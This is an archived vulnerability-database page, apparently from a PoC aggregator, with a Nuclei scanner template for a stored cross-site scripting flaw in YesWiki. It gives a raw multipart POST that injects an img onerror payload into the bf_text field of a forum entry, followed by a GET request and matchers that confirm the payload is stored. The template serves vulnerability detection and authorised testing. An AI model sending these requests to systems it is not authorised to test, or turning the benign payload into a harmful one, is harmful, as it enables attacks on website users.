---
title: 'yeswiki-stored-xss: YesWiki - Stored Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: yeswiki
product: YesWiki
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-stored-xss.yaml
biupoc_url: https://poc.biu.life/ti/BLdjpvTgN6ei8GZRCLCKwyy9ssp841T-B64KPbtUxHqAxTzj-kRy9c0ULJA3I7OhKwtmrRJ3vjG0FK_0lKOz46nLZakImXl-E1faCg
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-46346
- https://github.com/YesWiki/yeswiki/security/advisories/GHSA-59x8-cvxh-3mm4
- https://github.com/YesWiki/yeswiki/commit/0d4efc880a727599fa4f6d7a64cc967afe475530
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-46346
- https://github.com/advisories/GHSA-w59h-3x3q-3p6j
- https://nvd.nist.gov/vuln/detail/CVE-2025-24018
- https://z0enix.medium.com/cve-2025-24017-unauthenticated-dom-based-xss-in-yeswiki-4-4-5-cbe478e45119
- https://www.sentinelone.com/vulnerability-database/cve-2026-34598/
- https://nvd.nist.gov/vuln/detail/CVE-2026-34598
- https://app.opencve.io/cve/?vendor=yeswiki
---

# yeswiki-stored-xss: YesWiki - Stored Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BLdjpvTgN6ei8GZRCLCKwyy9ssp841T-B64KPbtUxHqAxTzj-kRy9c0ULJA3I7OhKwtmrRJ3vjG0FK_0lKOz46nLZakImXl-E1faCg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YesWiki
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YesWiki contains a stored contains a cross-site scripting vulnerability via the bf_text field when adding a new entry for Forum.

## PoC

```yaml
id: yeswiki-stored-xss

info:
  name: YesWiki - Stored Cross-Site Scripting
  author: arafatansari
  severity: high
  description: |
    YesWiki contains a stored contains a cross-site scripting vulnerability via the bf_text field when adding a new entry for Forum.
  reference:
    - https://huntr.dev/bounties/5f27a9b1-c092-47e2-8092-a81298a4b932/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:a:yeswiki:cercopitheque:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.html:"yeswiki"
    product: cercopitheque
    vendor: yeswiki
  tags: yeswiki,xss,stored-xss,huntr,intrusive,vuln

http:
  - raw:
      - |
        POST /?BazaR&vue=saisir&action=saisir_fiche&id=2 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryT8dS2PT0WtxACLyu

        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="bf_titre"

        blog
        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="bf_text"

        "><img src=x onerror=console.log(123);>
        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="file"; filename=""
        Content-Type: application/octet-stream

        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="bf_description"

        abcd
        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="fichierbf_file"; filename=""
        Content-Type: application/octet-stream

        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="antispam"

        1
        ------WebKitFormBoundaryT8dS2PT0WtxACLyu
        Content-Disposition: form-data; name="id_typeannonce"

        2
        ------WebKitFormBoundaryT8dS2PT0WtxACLyu--
      - |
        GET /?BazaR&vue=consulter HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "contains(header_2, 'text/html') && contains(header_2, 'YesWiki')"
          - "status_code_2 == 200"
          - contains(body_2, '><img src=x onerror=console.log(123);>')
        condition: and
# digest: 4b0a00483046022100d5eeda1b8a922318976de1e085e89e1299bb553b3fdf02050ee404b81a55ba62022100f8188b9b2344e52f7cae49bd3691847aacdc852dd61223172c196ae55ab4bc83:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yeswiki-stored-xss-yeswiki-stored-cross-site-scripting.yaml`](../../pocs/2025/2025_yeswiki-stored-xss-yeswiki-stored-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/yeswiki-stored-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-46346
- https://github.com/YesWiki/yeswiki/security/advisories/GHSA-59x8-cvxh-3mm4
- https://github.com/YesWiki/yeswiki/commit/0d4efc880a727599fa4f6d7a64cc967afe475530
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-46346
- https://github.com/advisories/GHSA-w59h-3x3q-3p6j
- https://nvd.nist.gov/vuln/detail/CVE-2025-24018
- https://z0enix.medium.com/cve-2025-24017-unauthenticated-dom-based-xss-in-yeswiki-4-4-5-cbe478e45119
- https://www.sentinelone.com/vulnerability-database/cve-2026-34598/
- https://nvd.nist.gov/vuln/detail/CVE-2026-34598
- https://app.opencve.io/cve/?vendor=yeswiki
